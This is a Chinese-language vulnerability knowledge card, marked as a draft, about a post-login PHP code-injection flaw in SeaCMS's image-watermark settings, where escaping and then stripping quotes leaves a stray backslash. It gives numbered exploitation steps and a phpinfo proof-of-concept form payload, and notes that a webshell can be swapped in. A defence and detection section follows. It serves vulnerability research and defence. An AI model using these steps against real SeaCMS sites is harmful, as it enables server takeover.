---
id: web-php-rce-seacms-admin-config-mark-quote-escape-inversion-php-write
title: SeaCMS 后台图片水印设置写配置：addslashes 后再删单引号造成转义反转，悬挂反斜杠吃掉闭合引号注入 PHP 代码
type: scenario
domain: web
path: web/php/rce
technique: seacms-config-mark-escape-inversion-php-code-write
aliases:
- SeaCMS 后台 getshell
- 海洋CMS 水印设置 代码写入
- admin_config_mark.php 代码注入
- 转义反转 addslashes str_replace
- inc_photowatermark_config.php 写马
tags:
- php
- seacms
- cms
- file-write
- code-injection
- escape-bypass
- backend
- rce
- code-audit
cve: []
severity: high
confidence: medium
status: draft
created: '2026-11-16'
updated: '2026-11-16'
---

## 一句话结论

SeaCMS 后台「图片水印设置」保存时先把全局变量写入 `data/mark/inc_photowatermark_config.php`：全局过滤对参数做 `addslashes`（`'` → `\'`），保存逻辑随后又用 `str_replace("'","",...)` 删掉单引号，使 `\'` 变成悬挂的 `\`；该反斜杠紧贴生成代码中变量值的闭合单引号，把闭合引号转义掉，字符串未终止，攻击者再借下一个可控配置字段写入 `;代码;//` 即可向配置文件注入任意 PHP 代码，访问/包含该配置文件时执行。

## 原理

- **入口与全局过滤**：`admin/admin_config_mark.php` 开头 `require_once dirname(__FILE__)."/config.php"` → `config.php` → `inc/common.php` → `inc/filter.inc.php`。该文件对 `_GET/_POST/_COOKIE` 逐层遍历并执行 `${$k} = _FilterAll($k, $v)`；`_FilterAll` 在 `$magic_quotes_gpc` 为真时对值执行 `addslashes($svar)`，即单引号变为 `\'`。
- **保存逻辑**：`admin_config_mark.php` 的 `$dopost=='save'` 分支定义 `$vars = array('photo_markup','photo_markdown','photo_marktype','photo_width','photo_height','photo_waterpos','photo_watertext','photo_fontsize','photo_fontcolor','photo_marktrans','photo_diaphaneity')`，对每个变量：
  ```php
  ${$y} = str_replace("'", "", ${$y});
  $configstr .= "\$$y = '${$y}';\r\n";
  ```
  最后拼上 `<?php` / `?>` 用 `fopen($ImageWaterConfigFile, "w")` 写入 `sea_DATA."/mark/inc_photowatermark_config.php"`。
- **转义反转**：全局过滤把用户输入的 `x'` 变成 `x\'`；保存时 `str_replace("'", "", ...)` 删除引号字符后剩 `x\`。写入配置文件成为 `$photo_markup = 'x\';` —— 反斜杠紧贴模板的闭合单引号，将其转义，单引号字符串不在此结束，而是继续吞入换行与后续配置行，直到遇到下一个未转义的单引号（即下一个配置项的**开**引号）。自此之后的内容被当作 PHP 代码解析。
- **注入成型**：由于 `$vars` 中多个字段都来自用户输入，可用两个字段配合：第一个字段以 `'` 结尾制造悬挂 `\`；第二个字段填 `;phpinfo();//`（不含引号，不受 addslashes 影响），生成的配置为：
  ```php
  $photo_markup = 'x\';
  $photo_markdown = ';phpinfo();//';
  ```
  解析时前一行字符串在第二行开引号处结束，随后 `;phpinfo();//` 作为语句执行，末尾 `';` 被 `//` 注释，配置文件被 include 或直接访问即触发代码执行。
- **原文范围**：原文（标题「后台防护逻辑漏洞导致 GETSHELL」）完整分析了全局过滤与保存逻辑的转义反转，并展示写入后的配置文件内容，但未给出最终利用 payload 与 getshell 截图；本卡 payload 为按上述源码推导的两字段组合，复现需自行验证。

## 触发条件

- 攻击者持有 SeaCMS 后台管理员会话，可访问「图片水印设置」并提交保存。
- 全局过滤实际执行 `addslashes`（`magic_quotes_gpc` 生效的 PHP 环境或 SeaCMS 的等效实现）。
- `data/mark/inc_photowatermark_config.php` 可由 Web 进程写入；配置文件可直接访问或被水印相关功能 include（否则需等待业务触发）。

## 利用步骤

1. 登录后台，打开「系统 → 图片水印设置」页面。
2. 在 `photo_markup` 填入 `x'`（制造 `x\` 悬挂反斜杠），在 `photo_markdown` 填入 `;phpinfo();//`（注入语句），保持其他项默认，点击确定提交。
3. 查看 `data/mark/inc_photowatermark_config.php`，确认出现 `$photo_markup = 'x\';` 与紧随其后的注入语句。
4. 访问该配置文件（或触发调用水印配置的功能），`phpinfo()` 执行；将注入语句替换为一句话木马/隐蔽代码即可 getshell。

## PoC

表单提交（后台水印设置保存请求）：

```text
photo_markup=x'
photo_markdown=;phpinfo();//
photo_marktype=1
photo_width=100
photo_height=100
photo_waterpos=1
photo_watertext=www.seacms.net
photo_fontsize=12
photo_fontcolor=#FF0000
photo_marktrans=100
photo_diaphaneity=100
dopost=save
```

写入后的配置文件关键片段：

```php
<?php
$photo_markup = 'x\';
$photo_markdown = ';phpinfo();//';
...
?>
```

## 变体与关联

- 同类「后台把用户输入拼进 PHP 配置文件」：[[web-php-rce-cmseasy-thirdparty-header-footer-write-php]]（写 header-js.html 被模板包含）、[[web-php-rce-foxcms-taglib-id-code-injection]]（标签库参数拼 PHP）。
- 转义反转思路可推广：凡是「先 addslashes 转义、后又删除引号字符」的双重处理，都会把攻击者的 `\'` 还原成 `\`，在单引号包裹的生成代码中形成悬挂转义符；适用于配置写入、代码生成、模板生成等场景。
- SeaCMS 其他入口：[[web-generic-sqli-seacms-admin-members-multi-param]]、[[web-generic-sqli-seacms-dmku-unauth-danmaku-edit]]（后台 SQL 注入），与本草稿的文件写入可组合。

## 检测与防御

- 生成配置文件时不要手工拼接 `$name = 'value';`，应使用 `var_export()`/`json_encode()` 等安全序列化，或在保存前拒绝含单引号、反斜杠、换行的值。
- 不要「先 addslashes 再删除引号」这类双重处理；要么统一转义一次并保持引号，要么彻底移除特殊字符（包括反斜杠）。
- `data/` 等可写目录禁止 PHP 解析（Nginx 对 data 目录 `location ~ \.php$ { deny all; }`），配置文件改存非 Web 路径。
- 检测：`data/mark/inc_photowatermark_config.php` 出现反斜杠结尾的变量值、`;`、函数调用或非预期代码；后台保存水印设置后紧跟该文件访问/包含的异常请求。
